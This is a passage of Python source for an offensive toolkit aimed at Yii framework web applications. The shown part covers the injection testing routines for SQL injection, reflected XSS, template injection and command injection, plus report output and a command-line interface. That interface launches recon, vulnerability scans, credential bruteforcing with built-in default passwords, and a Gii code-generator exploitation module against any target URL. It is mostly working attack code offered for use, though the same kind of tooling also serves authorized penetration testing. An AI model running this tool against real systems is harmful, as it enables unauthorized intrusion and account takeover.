            resp = self.client.get(url)
            if resp:
                for sig in error_sigs:
                    if sig.lower() in resp.text.lower():
                        r = {"type": "SQLi", "param": target_param, "payload": payload, "url": url}
                        vuln(f"SQLi [{target_param}] payload={payload} → {sig}")
                        self.results.append(r)
                        return

    def _test_xss(self, base_url, params, target_param):
        for payload in self.XSS_PAYLOADS:
            p = {**params, target_param: payload}
            url = self._build_url(base_url, p)
            resp = self.client.get(url)
            if resp and payload in resp.text:
                r = {"type": "XSS", "param": target_param, "payload": payload, "url": url}
                vuln(f"Reflected XSS [{target_param}] payload reflected unencoded")
                self.results.append(r)
                return

    def _test_ssti(self, base_url, params, target_param):
        for payload in self.SSTI_PAYLOADS:
            p = {**params, target_param: payload}
            url = self._build_url(base_url, p)
            resp = self.client.get(url)
            if resp and "49" in resp.text:  # 7*7=49
                r = {"type": "SSTI", "param": target_param, "payload": payload, "url": url}
                vuln(f"SSTI [{target_param}] → expression evaluated to 49")
                self.results.append(r)
                return

    def _test_cmdi(self, base_url, params, target_param):
        for payload in self.CMD_PAYLOADS[:3]:
            p = {**params, target_param: payload}
            url = self._build_url(base_url, p)
            resp = self.client.get(url)
            if resp and re.search(r"uid=\d+|root:|www-data", resp.text):
                r = {"type": "CMDi", "param": target_param, "payload": payload, "url": url}
                vuln(f"Command Injection [{target_param}] → command output detected")
                self.results.append(r)
                return

    def _report(self):
        if not self.results:
            info("No injection vulnerabilities found on tested parameters")
        else:
            success(f"{len(self.results)} injection findings:")
            for r in self.results:
                print(f"  {C.RED}[{r['type']}]{C.RESET} {r['param']} → {r['payload']}")

# ──────────────────────────────────────────────────────────────────────────────
# REPORT GENERATOR
# ──────────────────────────────────────────────────────────────────────────────

class ReportGenerator:
    def __init__(self, target: str, results: dict):
        self.target  = target
        self.results = results
        self.ts      = datetime.now().strftime("%Y%m%d_%H%M%S")

    def save_json(self, path: str = None):
        if not path:
            path = f"dct_yii_report_{self.ts}.json"
        data = {
            "tool":       "DCT Yii Toolkit",
            "author":     "baba01hacker | Doraemon Cyber Team",
            "target":     self.target,
            "timestamp":  self.ts,
            "results":    self.results,
        }
        with open(path, "w") as f:
            json.dump(data, f, indent=2)
        success(f"JSON report saved: {path}")
        return path

    def print_summary(self):
        section("FINAL SUMMARY")
        fp = self.results.get("fingerprint", {})
        sc = self.results.get("recon", {})
        vl = self.results.get("vulns", [])

        info(f"Target       : {self.target}")
        info(f"Is Yii       : {fp.get('is_yii', False)}")
        info(f"Version      : {fp.get('version', 'unknown')}")
        info(f"FW Version   : {fp.get('framework_version', 'unknown')}")
        info(f"Debug Mode   : {fp.get('debug_mode', False)}")
        info(f"Gii Exposed  : {fp.get('gii_enabled', False)}")
        info(f"Routes Found : {len(sc.get('routes', []))}")
        info(f"Exposed Files: {len(sc.get('files', []))}")
        info(f"Vulns Found  : {len(vl)}")

        if vl:
            print()
            for v in vl:
                sev_color = C.RED if v['severity'] in ('CRITICAL', 'HIGH') else C.YELLOW
                print(f"  {sev_color}[{v['severity']}]{C.RESET} {v['name']}")

        print(f"\n{C.DIM}  baba01hacker | Doraemon Cyber Team (DCT){C.RESET}\n")

# ──────────────────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        description="DCT Yii Framework Recon & Exploit Toolkit | baba01hacker",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog="""
Modules:
  all        Run all modules (fingerprint + recon + vulns)
  fp         Fingerprint only
  recon      Discovery / path enumeration
  vulns      Vulnerability scanning
  bruteforce Credential bruteforce (requires --wordlist or --userlist/--passlist)
  inject     Injection testing on a specific URL (requires --url)
  gii        Attempt Gii code generator exploitation

Examples:
  %(prog)s -t http://target.com all
  %(prog)s -t http://target.com fp recon vulns
  %(prog)s -t http://target.com bruteforce --userlist users.txt --passlist pass.txt
  %(prog)s -t http://target.com inject --url "http://target.com/index.php?r=post/view&id=1"
  %(prog)s -t http://target.com gii
        """
    )
    p.add_argument("-t", "--target",    required=True, help="Target base URL")
    p.add_argument("modules",           nargs="+",     help="Modules to run (see below)")
    p.add_argument("--version",         choices=["yii1","yii2","auto"], default="auto",
                   help="Yii version (default: auto-detect)")
    p.add_argument("--threads",         type=int, default=10, help="Threads for scanning (default: 10)")
    p.add_argument("--timeout",         type=int, default=15, help="HTTP timeout in seconds")
    p.add_argument("--delay",           type=float, default=0.3, help="Delay between bruteforce attempts")
    p.add_argument("--proxy",           help="HTTP proxy (http://host:port)")
    p.add_argument("--cookie",          help="Session cookie (name=value)")
    p.add_argument("--userlist",        help="Username wordlist file")
    p.add_argument("--passlist",        help="Password wordlist file")
    p.add_argument("--url",             help="Specific URL for injection testing")
    p.add_argument("--output",          help="Output JSON report file")
    p.add_argument("--ua",              default=DEFAULT_UA, help="Custom User-Agent")
    p.add_argument("--no-verify-ssl",   action="store_true", default=True)
    return p.parse_args()

def load_wordlist(path: str) -> list:
    if not path or not os.path.isfile(path):
        return []
    with open(path) as f:
        return [l.strip() for l in f if l.strip()]

def main():
    banner()
    args = parse_args()

    # Build HTTP client
    cookies = {}
    if args.cookie:
        for part in args.cookie.split(";"):
            if "=" in part:
                k, v = part.strip().split("=", 1)
                cookies[k] = v

    client = HttpClient(
        proxy=args.proxy,
        timeout=args.timeout,
        verify_ssl=False,
        user_agent=args.ua,
        cookies=cookies,
    )

    target  = args.target.rstrip("/")
    results = {}
    version = args.version

    modules = set(args.modules)
    run_all = "all" in modules

    # ── FINGERPRINT ──────────────────────────────────────────────────────────
    if run_all or "fp" in modules or version == "auto":
        fp = YiiFingerprinter(client, target)
        fp_result = fp.run()
        results["fingerprint"] = fp_result
        if version == "auto":
            version = fp_result.get("version", "yii2")
            if version == "unknown":
                version = "yii2"

    # ── RECON ─────────────────────────────────────────────────────────────────
    if run_all or "recon" in modules:
        recon = YiiReconScanner(client, target, version=version, threads=args.threads)
        recon_result = recon.run()
        results["recon"] = recon_result

    # ── VULNS ─────────────────────────────────────────────────────────────────
    if run_all or "vulns" in modules:
        vs = YiiVulnScanner(client, target, version=version)
        vuln_result = vs.run()
        results["vulns"] = vuln_result

    # ── BRUTEFORCE ───────────────────────────────────────────────────────────
    if "bruteforce" in modules:
        usernames = load_wordlist(args.userlist) or ["admin", "administrator", "user", "test", "root"]
        passwords = load_wordlist(args.passlist) or ["admin", "password", "123456", "admin123", "pass", "test"]
        bf = YiiAuthBruteforcer(client, target, version=version)
        bf_result = bf.bruteforce(usernames, passwords, delay=args.delay)
        results["bruteforce"] = bf_result

    # ── INJECTION ─────────────────────────────────────────────────────────────
    if "inject" in modules:
        if not args.url:
            error("--url required for inject module")
        else:
            inj = YiiInjectionTester(client, target)
            inj.test_url(args.url)
            results["injection"] = inj.results

    # ── GII EXPLOIT ───────────────────────────────────────────────────────────
    if "gii" in modules:
        ge = GiiExploiter(client, target)
        ge.run()

    # ── REPORT ────────────────────────────────────────────────────────────────
    rg = ReportGenerator(target, results)
    rg.print_summary()
    rg.save_json(args.output)

if __name__ == "__main__":
    main()
